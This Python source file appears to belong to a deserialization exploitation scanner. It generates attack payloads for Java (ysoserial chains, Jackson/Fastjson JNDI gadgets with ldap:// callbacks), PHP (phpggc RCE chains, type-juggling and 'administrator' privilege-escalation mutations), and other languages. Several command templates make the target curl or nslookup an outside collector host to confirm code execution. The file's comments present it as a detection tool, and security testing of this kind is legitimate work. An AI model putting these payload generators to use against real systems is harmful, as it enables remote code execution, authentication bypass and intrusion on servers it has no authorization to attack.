import subprocess
import base64
import os
import re
import pickle
import sys
import urllib.request
from urllib.parse import urlparse

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tool_config import get_tool_path, get_oob_domain, get_oob_ldap_target
from Utility.schemas import ExploitResult, MutationVector, Mutations, MutationPayload

_JAVA_AVAILABLE: bool | None = None


def _java_available() -> bool:
    """Whether a JRE is on PATH. Checked once and cached — without it, every
    ysoserial attempt would spawn a failing subprocess, flooding logs and making
    a large scan crawl."""
    global _JAVA_AVAILABLE
    if _JAVA_AVAILABLE is None:
        try:
            subprocess.run(["java", "-version"], capture_output=True, timeout=5)
            _JAVA_AVAILABLE = True
        except Exception:
            _JAVA_AVAILABLE = False
    return _JAVA_AVAILABLE


class PayloadMutation:

    YSOSERIAL_PATH = get_tool_path("ysoserial")

    # One local test command for every language (2026-11-30, user-approved; PHP did this first).
    # The oracle never reads command output (status/length/content diff + gadget-exception
    # markers only), so id/whoami/hostname gave the same signal at 3x the requests. `whoami`
    # is the one that exists on Linux, macOS AND Windows (`id` is missing on Windows targets).
    TEST_COMMANDS = ["whoami"]

    JAVA_CHAIN_MAP = {
        "CommonsCollections": [ 
            "CommonsCollections6",
            "CommonsCollections1",
            "CommonsCollections4",
        ],
        "TemplatesImpl": [
            "Jdk7u21",
            "CommonsCollections4",
        ],
        "Spring": [
            "Spring1",
            "Spring2",
        ],
        "Groovy": [
            "Groovy1",
        ],
        "JNDI": [
            "CommonsCollections6",
            "Spring1",
        ],
        "Rome": [
            "ROME",
        ],
    }

    def __init__(self, exploit_result: ExploitResult, vector: MutationVector) -> None:
        self.exploit = exploit_result
        self.vector  = vector
        self.probe: str = exploit_result.get("suggested_probe") or ""
        self.etype: str = exploit_result.get("exploit_type") or ""

    def mutate(self) -> Mutations:
        if self.probe == "ysoserial":
            # 2026-12-01 (user: option A): a gadget keyword matched -> keep the in-band chains AND add
            # the same OOB canaries the Unknown-Gadget branch gets (URLDNS + the keyword's own chains
            # x nslookup/curl). Before, this branch sent only `whoami`: no token, so a blind sink could
            # never be confirmed, while weaker Unknown-Gadget vectors could.
            inband = self._mutate_java()
            if any("error" in m for m in inband):   # no jar / no java: report it once
                return inband
            return inband + self._mutate_java_urldns() + self._mutate_java_rce_escalation()
        if self.probe == "urldns_probe":
            return self._mutate_java_urldns() + self._mutate_java_rce_escalation()
        if self.probe in ("gadget_chain", "magic_method"):
            return self._php_mutation() + self._mutate_php_oob()
        if self.probe in ("flip_boolean", "modify_string","modify_integer"):
            return self.__mutated_php_choose() + [m for m in self._php_mutation() if "error" not in m] + self._mutate_php_oob()
        if self.probe == "pickle_exec":
            return self._mutate_pickle() + self._mutate_pickle_oob()
        if self.probe == "jsonpickle_exec":
            return self._mutate_jsonpickle()
        if self.probe == "yaml_exec":
            return self._mutate_yaml()
        if self.probe in ("node_serialize", "proto_pollution"):
            return self._mutate_nodejs()
        if self.probe == "ruby_marshal":
            return self._mutate_ruby()
        if self.probe == "oj_object":
            return self._mutate_oj()
        if self.probe in ("viewstate", "dotnet_deser"):
            return self._mutate_dotnet_viewstate() + self._mutate_dotnet_oob()
        if self.probe == "jsonnet":
            return self._mutate_dotnet_jsonnet() + self._mutate_dotnet_oob()
        if self.probe in ("rce", "phar_deser", "ssrf", "php_input", "lfi", "code_inject", "traversal", "stream"):
            return self._mutate_wrapper()
        if self.probe == "jackson_manual":
            return self._mutate_jackson_oob()
        if self.probe == "fastjson_manual":
            return self._mutate_fastjson_oob()
        return []


    def _resolve_chains(self) -> list[str]:
        for key, chains in self.JAVA_CHAIN_MAP.items():
            if key.lower() in self.etype.lower():
                return chains
        # Fallback when no gadget keyword matched ("Unknown Gadget", the common Java-native case).
        # CommonsBeanutils1 (2026-12-01): for plain (unencrypted) ObjectInputStream sinks whose
        # classpath has commons-beanutils but not commons-collections, which the CC chains need.
        # (Famous from Apache Shiro, but Shiro's rememberMe is AES-encrypted — without the key this
        # tool can't deliver to it.) Only this Unknown-Gadget fallback carries it; a captured blob
        # naming beanutils classes is labelled "CommonsCollections Gadget" upstream (keyword
        # "org.apache.commons") and takes JAVA_CHAIN_MAP's CC group instead — kept as is (user).
        # CommonsCollections4 (2026-12-07, user): CC1/CC6 only fire on commons-collections 3.x; CC4
        # targets commons-collections4:4.0 (e.g. PortSwigger "Exploiting Java deserialization with
        # Apache Commons"). It sat only in the keyword groups, which a session cookie naming just the
        # app's own class never reaches. Appended last so earlier attempt indices stay unchanged.
        return ["CommonsCollections6", "CommonsCollections1", "Spring1", "CommonsBeanutils1",
                "CommonsCollections4"]

    def _get_java_flags(self) -> list[str]:
        try:
            result = subprocess.run(
                ["java", "-version"],
                capture_output=True,
                text=True
            )
            output = result.stderr + result.stdout
            if '"1.' in output:
                return []   
            return [
                "--add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED",
                "--add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED",
                "--add-opens=java.base/java.net=ALL-UNNAMED",
                "--add-opens=java.base/java.util=ALL-UNNAMED",
                "--add-opens=java.base/sun.reflect.annotation=ALL-UNNAMED",
            ]
        except Exception:
            return []

    def _run_ysoserial(self, chain: str, command: str) -> str | None:
        if not os.path.exists(self.YSOSERIAL_PATH):
            return None
        if not _java_available():
            return None
        try:
            flags = self._get_java_flags()
            cmd   = ["java"] + flags + ["-jar", self.YSOSERIAL_PATH, chain, command]

            result = subprocess.run(
                cmd,
                capture_output=True,
                timeout=15
            )

            if result.returncode == 0 and result.stdout:
                return base64.b64encode(result.stdout).decode()

            return None

        except subprocess.TimeoutExpired:
            print(f"[!] Timeout: {chain}")
            return None
        except (FileNotFoundError, PermissionError, OSError) as e:
            print(f"[!] Could not run java/ysoserial: {e}")
            return None

    def _make_payload(self, ptype: str, chain: str | None, command: str | None, b64: str) -> MutationPayload:
        
        url_safe = b64.replace('+', '%2B').replace('=', '%3D').replace('/', '%2F')

        return {
            "type":              ptype,
            "chain":             chain,
            "command":           command,
            "payload":           b64,
            "payload_urlencoded": url_safe,
            "location":          self.vector.get("location"),
            "name":              self.vector.get("name"),
            "url":               self.vector.get("url"),
            "method":            self.vector.get("method"),
            "encoding":          "base64",
            "encoding_chain":    self.vector.get("encoding_chain") or [],
            "request_context":   self.vector.get("request_context"),
            "transform_chain":   self.vector.get("transform_chain"),
            "slot_value":        self.vector.get("slot_value"),
        }

    def _mutate_java(self) -> Mutations:
        results: Mutations = []
        chains  = self._resolve_chains()

        if not os.path.exists(self.YSOSERIAL_PATH):
            return [{
                "error":   "ysoserial-all.jar not found",
                "hint":    f"Place ysoserial-all.jar at: {os.path.abspath(self.YSOSERIAL_PATH)}",
                "command": f"java -jar ysoserial-all.jar {chains[0]} 'id' > payload.ser"
            }]

        for chain in chains:
            for cmd in self.TEST_COMMANDS:
                print(f"[*] Trying {chain} -> {cmd}")
                b64 = self._run_ysoserial(chain, cmd)
                if b64:
                    results.append(self._make_payload("java_deser", chain, cmd, b64))
                    print(f"[+] Generated: {chain}")
                else:
                    print(f"[-] Failed: {chain}")

        if not results:
            return [{
                "error": "ysoserial-all.jar found but could not execute any chain",
                "hint": "Check that 'java' is installed and on PATH (run 'java -version' to verify)",
                "command": f"java -jar {os.path.abspath(self.YSOSERIAL_PATH)} {chains[0]} 'id'",
            }]

        return results


    def _mutate_java_urldns(self) -> Mutations:
        if not os.path.exists(self.YSOSERIAL_PATH):
            return [{
                "error": "ysoserial-all.jar not found",
                "hint":  "java -jar ysoserial-all.jar URLDNS 'http://YOUR_CANARY' | base64"
            }]

        oob_domain = get_oob_domain()
        if oob_domain:
            canary = f"http://{oob_domain}"
            note = f"Configured OOB domain — check {oob_domain}'s interaction log for a DNS/HTTP callback"
        else:
            canary = "http://canary.REPLACE_WITH_YOUR_INTERACTSH_DOMAIN.com"
            note = "No OOB domain configured — set 'oob_domain' in config.json (or ETHICALQUOC_OOB_DOMAIN) to your Interactsh/Burp Collaborator subdomain"

        b64 = self._run_ysoserial("URLDNS", canary)

        if b64:
            payload = self._make_payload("java_urldns", "URLDNS", canary, b64)
            payload["note"] = note
            return [payload]

        return []

    RCE_ESCALATION_OOB_COMMANDS = [
        "nslookup {domain}",
        "curl http://{domain}/cc-rce-confirmed",
    ]

    def _mutate_java_rce_escalation(self) -> Mutations:
        if not os.path.exists(self.YSOSERIAL_PATH):
            return []

        oob_domain = get_oob_domain()
        if not oob_domain:
            return []

        results: Mutations = []
        for chain in self._resolve_chains():
            for cmd_template in self.RCE_ESCALATION_OOB_COMMANDS:
                command = cmd_template.format(domain=oob_domain)
                b64 = self._run_ysoserial(chain, command)
                if b64:
                    payload = self._make_payload("java_rce_escalation", chain, command, b64)
                    origin = ("gadget keyword matched — OOB canary on that chain"
                              if self.probe == "ysoserial" else
                              "unconfirmed Java deserialization, no specific gadget keyword matched")
                    payload["note"] = (
                        f"Escalated from {origin} — check {oob_domain}'s interaction log for an "
                        "inbound DNS/HTTP callback to confirm this gadget chain actually executed "
                        "on the target"
                    )
                    results.append(payload)

        return results


    JACKSON_OOB_GADGETS = [
        ("com.sun.rowset.JdbcRowSetImpl", '["com.sun.rowset.JdbcRowSetImpl",{{"dataSourceName":"ldap://{domain}/a","autoCommit":true}}]'),
        ("org.springframework.beans.factory.config.PropertyPathFactoryBean",
         '["org.springframework.beans.factory.config.PropertyPathFactoryBean",'
         '{{"targetBeanName":"ldap://{domain}/a","propertyPath":"foo",'
         '"beanFactory":["org.springframework.jndi.support.SimpleJndiBeanFactory",'
         '{{"shareableResources":["ldap://{domain}/a"]}}]}}]'),
        ("com.mchange.v2.c3p0.JndiRefForwardingDataSource",
         '["com.mchange.v2.c3p0.JndiRefForwardingDataSource",'
         '{{"jndiName":"ldap://{domain}/a","loginTimeout":"0"}}]'),
    ]

    JACKSON_OOB_GADGETS_GENERIC_BYPASS = [
        ("java.util.ArrayList<com.sun.rowset.JdbcRowSetImpl>",
         '["java.util.ArrayList<com.sun.rowset.JdbcRowSetImpl>",'
         '[{{"dataSourceName":"ldap://{domain}/a","autoCommit":true}}]]'),
        ("java.util.ArrayList<org.springframework.beans.factory.config.PropertyPathFactoryBean>",
         '["java.util.ArrayList<org.springframework.beans.factory.config.PropertyPathFactoryBean>",'
         '[{{"targetBeanName":"ldap://{domain}/a","propertyPath":"foo",'
         '"beanFactory":["org.springframework.jndi.support.SimpleJndiBeanFactory",'
         '{{"shareableResources":["ldap://{domain}/a"]}}]}}]]'),
        ("java.util.ArrayList<com.mchange.v2.c3p0.JndiRefForwardingDataSource>",
         '["java.util.ArrayList<com.mchange.v2.c3p0.JndiRefForwardingDataSource>",'
         '[{{"jndiName":"ldap://{domain}/a","loginTimeout":"0"}}]]'),
    ]

    def _mutate_jackson_oob(self) -> Mutations:
        oob_domain = get_oob_domain()
        if not oob_domain:
            return [{
                "error": "No OOB domain configured",
                "hint": "Set 'oob_domain' in config.json (or ETHICALQUOC_OOB_DOMAIN) to your Interactsh/Burp Collaborator subdomain",
            }]

        ldap_target = get_oob_ldap_target()  # host:LDAP-port/token (catcher), not the HTTP port
        results: Mutations = []
        all_gadgets = self.JACKSON_OOB_GADGETS + self.JACKSON_OOB_GADGETS_GENERIC_BYPASS
        for gadget_class, template in all_gadgets:
            raw = template.format(domain=ldap_target)
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("jackson_oob", gadget_class, None, b64)
            payload["payload_raw"] = raw
            payload["note"] = (
                f"Jackson default/polymorphic typing confirmation only — check {oob_domain}'s "
                "interaction log for an inbound LDAP/DNS callback. This does NOT achieve RCE by "
                "itself: a real exploit additionally needs a rogue LDAP/RMI server returning a "
                "Reference plus a hosted malicious class, which this tool does not provide or run"
            )
            results.append(payload)

        return results


    # Fastjson 1.x AutoType JNDI gadgets — PLAIN objects {"@type":"com.X",...}, NOT Jackson's
    # wrapper-array. JdbcRowSetImpl/JndiRefForwardingDataSource/JndiDataSourceFactory perform a
    # JNDI lookup on the attacker-controlled ldap:// URL, which resolves OOB. Like Jackson, this
    # confirms AutoType deserialization but is NOT full RCE on its own (needs a rogue LDAP server
    # returning a Reference + a hosted malicious class, which this tool does not run).
    FASTJSON_OOB_GADGETS = [
        ("com.sun.rowset.JdbcRowSetImpl",
         '{{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{domain}/a","autoCommit":true}}'),
        ("com.mchange.v2.c3p0.JndiRefForwardingDataSource",
         '{{"@type":"com.mchange.v2.c3p0.JndiRefForwardingDataSource","jndiName":"ldap://{domain}/a","loginTimeout":"0"}}'),
        ("org.apache.ibatis.datasource.jndi.JndiDataSourceFactory",
         '{{"@type":"org.apache.ibatis.datasource.jndi.JndiDataSourceFactory",'
         '"properties":{{"data_source":"ldap://{domain}/a"}}}}'),
    ]

    def _mutate_fastjson_oob(self) -> Mutations:
        oob_domain = get_oob_domain()
        if not oob_domain:
            return [{
                "error": "No OOB domain configured",
                "hint": "Set 'oob_domain' in config.json (or ETHICALQUOC_OOB_DOMAIN) to your Interactsh/Burp Collaborator subdomain",
            }]

        ldap_target = get_oob_ldap_target()  # host:LDAP-port/token (catcher), not the HTTP port
        results: Mutations = []
        for gadget_class, template in self.FASTJSON_OOB_GADGETS:
            raw = template.format(domain=ldap_target)
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("fastjson_oob", gadget_class, None, b64)
            payload["payload_raw"] = raw
            payload["note"] = (
                f"Fastjson AutoType confirmation only — check {oob_domain}'s interaction log for "
                "an inbound LDAP/DNS callback. Does NOT achieve RCE by itself: a real exploit "
                "additionally needs a rogue LDAP/RMI server returning a Reference plus a hosted "
                "malicious class, which this tool does not provide or run"
            )
            results.append(payload)

        return results


    PHPGGC_PATH = get_tool_path("phpggc")
    
    PHP_GADGET_CHAINS_MAP = {
    "monolog": [
        "Monolog/FW1",
        "Monolog/RCE1",
        "Monolog/RCE2",
        "Monolog/RCE3",
        "Monolog/RCE4",
        "Monolog/RCE5",
        "Monolog/RCE6",
        "Monolog/RCE7",
        "Monolog/RCE8",
        "Monolog/RCE9",
    ],
    "guzzle": [
        "Guzzle/FW1",
        "Guzzle/INFO1",
        "Guzzle/RCE1",
    ],
    "swiftmailer": [
        "SwiftMailer/FD1",
        "SwiftMailer/FD2",
        "SwiftMailer/FR1",
        "SwiftMailer/FW1",
        "SwiftMailer/FW2",
        "SwiftMailer/FW3",
        "SwiftMailer/FW4",
    ],
    "laravel": [
        "Laravel/FD1",
        "Laravel/RCE1",
        "Laravel/RCE2",
        "Laravel/RCE3",
        "Laravel/RCE4",
        "Laravel/RCE5",
        "Laravel/RCE6",
        "Laravel/RCE7",
        "Laravel/RCE8",
        "Laravel/RCE9",
        "Laravel/RCE10",
        "Laravel/RCE11",
        "Laravel/RCE12",
        "Laravel/RCE13",
        "Laravel/RCE14",
        "Laravel/RCE15",
        "Laravel/RCE16",
        "Laravel/RCE17",
        "Laravel/RCE18",
        "Laravel/RCE19",
        "Laravel/RCE20",
        "Laravel/RCE21",
        "Laravel/RCE22",
    ],
    "symfony": [
        "Symfony/FD1",
        "Symfony/FW1",
        "Symfony/FW2",
        "Symfony/RCE1",
        "Symfony/RCE2",
        "Symfony/RCE3",
        "Symfony/RCE4",
        "Symfony/RCE5",
        "Symfony/RCE6",
        "Symfony/RCE7",
        "Symfony/RCE8",
        "Symfony/RCE9",
        "Symfony/RCE10",
        "Symfony/RCE11",
        "Symfony/RCE12",
        "Symfony/RCE13",
        "Symfony/RCE14",
        "Symfony/RCE15",
        "Symfony/RCE16",
    ],
    "yii": [
        "Yii/RCE1",
        "Yii/RCE2",
        "Yii2/RCE1",
        "Yii2/RCE2",
    ],
    "zend": [
        "ZendFramework/FD1",
        "ZendFramework/RCE1",
        "ZendFramework/RCE2",
        "ZendFramework/RCE3",
        "ZendFramework/RCE4",
        "ZendFramework/RCE5",
    ],
    "codeigniter": [
        "CodeIgniter4/FD1",
        "CodeIgniter4/FD2",
        "CodeIgniter4/FR1",
        "CodeIgniter4/RCE1",
        "CodeIgniter4/RCE2",
        "CodeIgniter4/RCE3",
        "CodeIgniter4/RCE4",
        "CodeIgniter4/RCE5",
        "CodeIgniter4/RCE6",
    ],
    "slim": [
        "Slim/RCE1",
    ],
    "wordpress": [
        "WordPress/RCE1",
        "WordPress/RCE2",
        "WordPress/Dompdf/RCE1",
        "WordPress/Dompdf/RCE2",
        "WordPress/Guzzle/RCE1",
        "WordPress/Guzzle/RCE2",
        "WordPress/P/WooCommerce/RCE1",
        "WordPress/P/WooCommerce/RCE2",
        "WordPress/P/YoastSEO/FW1",
    ],
    "drupal": [
        "Drupal/AT1",
        "Drupal/FD1",
        "Drupal/RCE1",
        "Drupal/SQLI1",
        "Drupal/SSRF1",
        "Drupal/XXE1",
        "Drupal7/FD1",
        "Drupal7/RCE1",
        "Drupal7/SQLI1",
        "Drupal7/SSRF1",
        "Drupal9/RCE1",
    ],
    "joomla": [
        "Joomla/FW1",
    ],
    "doctrine": [
        "Doctrine/FW1",
        "Doctrine/FW2",
        "Doctrine/RCE1",
        "Doctrine/RCE2",
    ],
    "thinkphp": [
        "ThinkPHP/FW1",
        "ThinkPHP/FW2",
        "ThinkPHP/RCE1",
        "ThinkPHP/RCE2",
        "ThinkPHP/RCE3",
        "ThinkPHP/RCE4",
    ],
    "typo3": [
        "Typo3/FD1",
    ],
    "cakephp": [
        "CakePHP/RCE1",
        "CakePHP/RCE2",
    ],
    "magento": [
        "Magento/FW1",
        "Magento/SQLI1",
        "Magento2/FD1",
        "Magento2/FD2",
    ],
}
    PHP_TYPE = {
        "system",
        "exec",
        "passthru",
        "unlink"
    }

    PHP_TEST_COMMANDS = TEST_COMMANDS   # same single command as every other language
    
    
    def _get_php_version(self) -> str:
        try:
            result = subprocess.run(["php", "-version"], capture_output=True, text=True)
            output = result.stdout + result.stderr
            if "PHP 5." in output: return "5"
            if "PHP 7." in output: return "7"
            if "PHP 8." in output: return "8"
            return "unknown"
        except Exception:
            return "unknown"
        
    def _php_mutation(self) -> Mutations:
        results: Mutations = []
        
        chains = self.__resolve_php_chain()
        if not os.path.exists(self.PHPGGC_PATH):
            return [{
                "error": "phpggc not found",
                "hint":  f"Place phpggc at: {self.PHPGGC_PATH}"
            }] 
        for chain in chains:
            for ptype in self._phpggc_functions(chain, self.PHP_TYPE):
                for cmd in self.PHP_TEST_COMMANDS:
                    result = self._run_phpggc(chain, ptype, cmd)
                    if result:
                        payload = self._make_payload("php_object", chain, cmd, result)
                        payload["function"] = ptype   # shown in the report's attempt header (None = "RCE: Command" chain)
                        results.append(payload)
                        print(f"[+] Generated: {chain}")

        if not results:
            return [{
                "error": "phpggc found but could not execute any chain",
                "hint": "Check that 'php' is installed and on PATH (run 'php -version' to verify)",
                "command": f"php {self.PHPGGC_PATH} {chains[0]} system id -b",
            }]

        return results
    
    
    # Memoization shared by EVERY PayloadMutation instance (one instance is built per vector, so a
    # per-instance cache would never hit). phpggc's output depends only on (chain, function,
    # command) — never on the request — so the same gadget string is reused across vectors; the
    # per-vector part (location/name/url via _make_payload, injection by the replayer) is still
    # done for each vector. Caches only the raw base64 string, never the _make_payload dict.
    # Lives in process memory only: one CLI run, or the whole lifetime of `serve` (restart it
    # after swapping the phpggc folder). Target responses / OOB hits are never cached.
    _PHPGGC_OK: dict[tuple[str, str, str], str] = {}   # (chain, function|"", command) -> payload
    _PHPGGC_REJECTED: set[tuple[str, str]] = set()     # (chain, function|"") phpggc refused
    _PHPGGC_FORM: dict[str, str] = {}                  # chain -> "command" | "function" (from `phpggc -i`)

    @classmethod
    def clear_phpggc_cache(cls) -> None:
        cls._PHPGGC_OK.clear()
        cls._PHPGGC_REJECTED.clear()
        cls._PHPGGC_FORM.clear()

    def _phpggc_arg_form(self, chain: str) -> str:
        """How phpggc wants the chain's arguments, read from `phpggc -i <chain>` ("Type : RCE: …"):
        "command" for type "RCE: Command" (`phpggc <chain> <command>`, e.g. Symfony/RCE1, which
        executes through proc_open), else "function" — the `<chain> <function> <command>` form the
        tool always used (type "RCE: Function Call"; other types are still refused by phpggc, as
        before). Cached per process; a failed lookup is not cached and falls back to "function"."""
        form = self._PHPGGC_FORM.get(chain)
        if form:
            return form
        try:
            info = subprocess.run(["php", self.PHPGGC_PATH, "-i", chain], capture_output=True, timeout=15)
            m = re.search(r"^Type\s*:\s*(.+)$", info.stdout.decode("utf-8", "replace"), re.M)
        except (subprocess.SubprocessError, OSError):
            return "function"
        if not m:
            return "function"
        form = "command" if m.group(1).strip().lower().startswith("rce: command") else "function"
        self._PHPGGC_FORM[chain] = form
        return form

    def _phpggc_functions(self, chain: str, functions) -> tuple:
        """The function argument(s) to build `chain` with: (None,) for an "RCE: Command" chain (it
        takes the command alone, so one payload per command), else each of `functions`."""
        return (None,) if self._phpggc_arg_form(chain) == "command" else tuple(functions)

    def _phpggc_args(self, chain: str, type: str | None, command: str) -> list[str]:
        return [chain, command] if type is None else [chain, type, command]

    def _run_phpggc(self, chain: str, type: str | None, command: str) -> str | None:
        # A rejection is keyed WITHOUT the command: phpggc refuses a (chain, function) pair for its
        # argument shape, not the command text — e.g. an "RCE: PHP Code" chain given
        # `<chain> <function> <command>` fails for whoami and curl alike. Keying on the command
        # would retry it for every OOB token. type=None = "RCE: Command" form (`<chain> <command>`).
        key_type = type or ""
        if (chain, key_type) in self._PHPGGC_REJECTED:
            return None
        cached = self._PHPGGC_OK.get((chain, key_type, command))
        if cached is not None:
            return cached
        try:
            cmd   = ["php", self.PHPGGC_PATH] + self._phpggc_args(chain, type, command) + ["-b"]
            result = subprocess.run(cmd, capture_output=True, timeout=15)

            if result.returncode == 0 and result.stdout:
                payload = result.stdout.decode().strip()
                self._PHPGGC_OK[(chain, key_type, command)] = payload
                return payload
            if result.returncode != 0:
                self._PHPGGC_REJECTED.add((chain, key_type))
            # Timeouts / missing php (handled below) are NOT cached: possibly transient.
            return None
        except subprocess.TimeoutExpired:
            print(f"[!] Timeout: {chain}")
            return None
        except (subprocess.SubprocessError, OSError, UnicodeDecodeError) as e:
            print(f"[!] Could not run php/phpggc: {e}")
            return None
        
    DEFAULT_PHP_CHAINS = ["Monolog/RCE1", "Laravel/RCE1", "Symfony/RCE1"]

    def __resolve_php_chain(self) -> list[str]:
        # A framework keyword PREPENDS its chains to the defaults instead of replacing them
        # (2026-12-01): Stage 6 matches framework names as substrings ("zendesk" -> zend, "slim"),
        # and replacing dropped Monolog/Laravel/Symfony for both in-band and OOB. A false match
        # now only adds payloads. Used by _php_mutation, _mutate_php_oob and the phar wrapper.
        for key, chain in self.PHP_GADGET_CHAINS_MAP.items():
            if key.lower() in self.etype.lower() and chain:
                return list(chain) + [c for c in self.DEFAULT_PHP_CHAINS if c not in chain]
        return list(self.DEFAULT_PHP_CHAINS)


    # Command-exec phpggc types usable for an OOB call-out (unlink can't curl).
    PHP_OOB_TYPES = ("system", "exec", "passthru")

    def _mutate_php_oob(self) -> Mutations:
        """Blind-confirmation variant for PHP object injection: build phpggc POP chains whose
        command curls the OOB collector over HTTP (the per-vector token is already baked into the
        domain by serve.py, so {oob_domain} is e.g. host:9000/<token>). A sink whose command output
        never surfaces in the response can still be confirmed by a callback. Mirrors the Java/.NET
        OOB canaries — without this, PHP only ran local `whoami`, whose output the tool can read
        only in-band. No-op unless an OOB domain is configured (and phpggc/php are available)."""
        oob_domain = get_oob_domain()
        if not oob_domain or not os.path.exists(self.PHPGGC_PATH):
            return []
        url = f"http://{oob_domain}/"
        cmd = f"curl {url}"
        results: Mutations = []
        for chain in self.__resolve_php_chain():
            for ptype in self._phpggc_functions(chain, self.PHP_OOB_TYPES):
                result = self._run_phpggc(chain, ptype, cmd)
                if result:
                    payload = self._make_payload("php_object_oob", chain, cmd, result)
                    payload["function"] = ptype
                    payload["note"] = (
                        f"Blind OOB canary — when unserialize() fires this POP chain the target runs "
                        f"`{cmd}`; check the collector log for this vector's token to confirm the sink "
                        "executed (needs the gadget library, e.g. monolog, loaded on the target)."
                    )
                    results.append(payload)
        return results


    def _read_php_token(self, payload: str, pos: int) -> dict | None:
        if pos >= len(payload):
            return None
        kind = payload[pos]
        if kind == 's':
            m = re.match(r's:(\d+):"', payload[pos:])
            if not m:
                return None
            declared = int(m.group(1))
            content_start = pos + m.end()
            content_end = content_start + declared
            if content_end + 2 > len(payload) or payload[content_end:content_end + 2] != '";':
                return None
            return {
                "start": pos, "end": content_end + 2, "kind": "s",
                "content": payload[content_start:content_end],
            }
        if kind in ("i", "d"):
            m = re.match(r"[id]:[^;]*;", payload[pos:])
            if not m:
                return None
            return {"start": pos, "end": pos + m.end(), "kind": kind}
        if kind == "b":
            m = re.match(r"b:[01];", payload[pos:])
            if not m:
                return None
            return {"start": pos, "end": pos + m.end(), "kind": "b"}
        if kind == "N":
            m = re.match(r"N;", payload[pos:])
            if not m:
                return None
            return {"start": pos, "end": pos + m.end(), "kind": "N"}
        if kind in ("a", "O"):
            brace = payload.find("{", pos)
            if brace == -1:
                return None
            depth = 1
            i = brace + 1
            while i < len(payload) and depth > 0:
                if payload[i] == "{":
                    depth += 1
                elif payload[i] == "}":
                    depth -= 1
                i += 1
            if depth != 0:
                return None
            return {"start": pos, "end": i, "kind": kind}
        return None

    @staticmethod
    def _php_bytes(text: str) -> bytes:
        """Back to bytes under the pipeline's latin-1 convention: a candidate decoded from
        base64/url/hex holds one char per byte, so latin-1 restores the exact bytes. The old
        `.encode()` (UTF-8) doubled every byte >= 0x80 — PHP `s:5:"José"` went out as
        bytes `Jos C3 83 C2 A9` (7 bytes vs s:5) and unserialize() failed (bug I, 2026-11-21).
        A candidate taken straight from a text HAR body may hold real chars > 0xFF ('ẻ');
        those were never byte dumps, so they go out as UTF-8."""
        try:
            return text.encode("latin-1")
        except UnicodeEncodeError:
            return text.encode("utf-8")

    def _iter_php_pairs(
        self, payload: str, start: int = 0, end: int | None = None, depth: int = 0
    ) -> list[tuple[dict | None, dict]]:
        if depth > 20:
            return []
        if end is None:
            end = len(payload)

        body_start = payload.find("{", start, end)
        if body_start == -1:
            val_tok = self._read_php_token(payload, start)
            return [(None, val_tok)] if val_tok else []

        pos = body_start + 1
        pairs: list[tuple[dict | None, dict]] = []
        while pos < end and payload[pos] != "}":
            key_tok = self._read_php_token(payload, pos)
            if key_tok is None:
                break
            pos = key_tok["end"]
            val_tok = self._read_php_token(payload, pos)
            if val_tok is None:
                break
            pos = val_tok["end"]
            if val_tok["kind"] in ("a", "O"):
                pairs.extend(self._iter_php_pairs(payload, val_tok["start"], val_tok["end"], depth + 1))
            else:
                pairs.append((key_tok, val_tok))
        return pairs

    MODIFY_STRING_HINTS = [
        "username", "user", "email", "login", "name",
        "role", "admin", "level", "access", "privilege",
        "taikhoan", "tendangnhap", "nguoidung", "dangnhap",
        "vaitro", "quantri", "quyen", "capdo", "truycap",
    ]
    TOKEN_HINTS = [
        "token", "secret", "key", "access", "auth", "session",
        "sig", "hash", "csrf", "nonce", "password", "pass", "api",
    ]

    def __type_juggle(self, payload: str) -> Mutations:
        results: Mutations = []
        string_vals = [(k, v) for (k, v) in self._iter_php_pairs(payload) if v["kind"] == "s"]

        for key_tok, val_tok in string_vals:
            if key_tok is None or not any(h in key_tok["content"].lower() for h in self.TOKEN_HINTS):
                continue
            mutated = payload[:val_tok["start"]] + "i:0;" + payload[val_tok["end"]:]
            encode_mutated = base64.b64encode(self._php_bytes(mutated)).decode()
            p = self._make_payload("type_juggle", f'{key_tok["content"]}->i:0', None, encode_mutated)
            p["note"] = "PHP type juggling: token/secret string field changed to integer 0 (0 == non-numeric string is true in PHP < 8.0)"
            results.append(p)

        priv = next((kv for kv in string_vals if kv[0]
                     and any(h in kv[0]["content"].lower() for h in self.MODIFY_STRING_HINTS)), None)
        secret = next((kv for kv in string_vals if kv[0]
                       and any(h in kv[0]["content"].lower() for h in self.TOKEN_HINTS)), None)
        if priv and secret and priv[1]["start"] != secret[1]["start"]:
            repls = [
                (priv[1], f's:{len("administrator")}:"administrator";'),
                (secret[1], "i:0;"),
            ]
            mutated = payload
            for val_tok, new_tok in sorted(repls, key=lambda r: r[0]["start"], reverse=True):
                mutated = mutated[:val_tok["start"]] + new_tok + mutated[val_tok["end"]:]
            encode_mutated = base64.b64encode(self._php_bytes(mutated)).decode()
            p = self._make_payload(
                "type_juggle_privesc",
                f'{priv[0]["content"]}=administrator + {secret[0]["content"]}=i:0',
                None, encode_mutated,
            )
            p["note"] = ("Combined privilege escalation: privilege field -> 'administrator' AND "
                         "secret/token field type-juggled to integer 0 (PHP loose-compare bypass)")
            results.append(p)

        return results

    def __flip_boolean(self, payload: str) -> Mutations:
        results: Mutations = []
        for _key_tok, val_tok in self._iter_php_pairs(payload):
            if val_tok["kind"] != "b":
                continue
            flipped = "1" if payload[val_tok["start"] + 2] == "0" else "0"
            new_token = f"b:{flipped};"
            mutated = payload[:val_tok["start"]] + new_token + payload[val_tok["end"]:]
            encode_mutated = base64.b64encode(self._php_bytes(mutated)).decode()
            results.append(self._make_payload("flip_boolean", None, None, encode_mutated))
        return results

    def __modify_string(self, payload: str) -> Mutations:
        results: Mutations = []
        test_values = ["administrator", "admin", "root", "superuser"]

        for key_tok, val_tok in self._iter_php_pairs(payload):
            if val_tok["kind"] != "s":
                continue
            if key_tok is None or key_tok["kind"] != "s":
                continue
            if not any(hint in key_tok["content"].lower() for hint in self.MODIFY_STRING_HINTS):
                continue

            original_val = val_tok["content"]
            for new_val in test_values:
                if new_val == original_val:
                    continue
                new_token = f's:{len(new_val)}:"{new_val}";'
                mutated = payload[:val_tok["start"]] + new_token + payload[val_tok["end"]:]
                encode_mutated = base64.b64encode(self._php_bytes(mutated)).decode()
                results.append(self._make_payload("modify_string", None, None, encode_mutated))
